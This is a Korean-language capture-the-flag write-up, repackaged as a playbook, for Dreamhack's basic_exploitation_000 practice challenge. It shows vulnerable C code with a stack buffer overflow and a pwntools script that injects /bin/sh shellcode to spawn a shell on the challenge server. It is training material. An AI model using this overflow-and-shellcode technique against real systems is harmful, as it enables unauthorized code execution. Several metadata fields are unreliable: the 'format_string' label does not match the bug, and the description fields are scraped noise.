# 드림핵(Dreamhack) basic exploitation 000 문제 풀이 | 페이로드 작성, 쉘 코드

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-F3E1DF5A5B4E7B32`
> Repository: url/bgm2020-tistory-com-dc76c51955
> Original path: https://bgm2020.tistory.com/6
> Source: https://bgm2020.tistory.com/6
> License: not stated
> Validation: unverified
> Verification: imported
> Category: binary_exploitation

**Category:** `binary_exploitation`
**Subcategory:** `format_string`
**Platform:** Bgm 2020 Tistory Com Dc 76 C 51955
**Difficulty:** 

## Description

2021. 1. 7. 19:18 basic_exploitation_000 문제 풀이 , dreamhack , pwntools , scanf 특징 , 드림핵 , 쉘 코드 , 포너블 inventory System - START 728x90 System - END

## Concept

2021. 1. 7. 19:18 basic_exploitation_000 문제 풀이 , dreamhack , pwntools , scanf 특징 , 드림핵 , 쉘 코드 , 포너블 inventory System - START 728x90 System - END

## Objective

Reproduce the documented solution for 드림핵(Dreamhack) basic exploitation 000 문제 풀이 | 페이로드 작성, 쉘 코드 and recover the flag.

## Prerequisites

- Install: pip install pwntools

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- 들어가기 앞서
- Pwntools
- Pwntools** (command 2)

## Tools

python, pwntools, ida

## Phases

### analysis: 들어가기 앞서

해당 문제는 기본적으로 C언어, 메모리 구조, BOF에 대한 개념을 알아야 풀 수 있는 문제이다. 오늘은 이러한 기초적인 부분에 대해서 다루지 않고 풀이에 대해서만 다룰 것이다. 아직 초보라서 제대로 정립되지 않은 부분이 많아서 추후에 기초적인 내용들을 정리해서 올릴 예정이다. 드림핵은 처음 해킹을 입문한 사람들의 위한 사이트로 주소는https://dreamhack.io/ 이다. 오늘 풀어볼 문제는 포너블 분야의 가장 기초적인 문제로 basic_exploitation_000문제이다. 문제를 보면 다음과 같다. basic_exploitation_000문제 basic_exploitation_000 서비스의 바이너리와 소스 코드를 문제에서 제공하고 있으며, 해당 서비스의 환경에 대한 정보도 더불어 제공하고 있다. 환경 정보를 살펴보면, 어떠한 보호 기법도 적용되지 않고 있다는 사실을 알 수 있다. 이 사실을 바탕으로 문제 파일을 다운로드 해서 분석해보자. 소스 코드는 다음과 같다. 친절하

```c
#include 
#include 
#include 
#include 

void alarm_handler() {
    puts("TIME OUT");
    exit(-1);
}

void initialize() {
    setvbuf(stdin, NULL, _IONBF, 0);
    setvbuf(stdout, NULL, _IONBF, 0);

    signal(SIGALRM, alarm_handler);
    alarm(30);
}

int main(int argc, char *argv[]) {

    char buf[0x80];

    initialize();
    
    printf("buf = (%p)\n", buf);
    scanf("%141s", buf);

    return 0;
}
```

**Expected:** return 값을 침범하기 전까지 바이트 수가 132 바이트라는 사실을 알 수 있다.

### analysis: **Pwntools**

Pwntools는 포너블 문제를 해결하는데 주로 사용되는 도구 중 하나로 리눅스 환경에서 exploit을 작성하는 것을 쉽게 할 수 있게 해주는 파이썬 라이브러리다. 칼리 리눅스에서 설치하는 방법은 간단하다. 다음 코드를 터미널에 입력해주면 된다. Pwntools 사이트: https://github.com/Gallopsled/pwntools 기본적으로 파이썬을 기반으로 하기 때문에 파이썬 문법으로 작성을 해주면 된다. 자세한 Pwntools 사용법이 궁금하다면 다음 사이트를 참조하세요! https://tekiter.tistory.com/4 그래서 Pwntools를 활용하여 페이로드를 직접 작성해보면 다음과 같다.

```bash
pip install pwntools
```

### analysis: **Pwntools** (command 2)

Pwntools는 포너블 문제를 해결하는데 주로 사용되는 도구 중 하나로 리눅스 환경에서 exploit을 작성하는 것을 쉽게 할 수 있게 해주는 파이썬 라이브러리다. 칼리 리눅스에서 설치하는 방법은 간단하다. 다음 코드를 터미널에 입력해주면 된다. Pwntools 사이트: https://github.com/Gallopsled/pwntools 기본적으로 파이썬을 기반으로 하기 때문에 파이썬 문법으로 작성을 해주면 된다. 자세한 Pwntools 사용법이 궁금하다면 다음 사이트를 참조하세요! https://tekiter.tistory.com/4 그래서 Pwntools를 활용하여 페이로드를 직접 작성해보면 다음과 같다.

```python
from pwn import *

p = remote("host1.dreamhack.games", 10268)

p.recvuntil("buf = (")

buf_address = int(p.recv(10), 16)

code = "\x31\xc0\x50\x68\x6e\x2f\x73\x68\x68\x2f\x2f\x62\x69\x89\xe3\x31\xc9\x31\xd2\xb0\x08\x40\x40\x40\xcd\x80"

code += "\x80"*106

code += p32(buf_address)

p.send(code)

p.interactive()
```

## Source

- Repository: `url/bgm2020-tistory-com-dc76c51955`
- Path: `https://bgm2020.tistory.com/6`
- Commit: ``
- URL: https://bgm2020.tistory.com/6

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
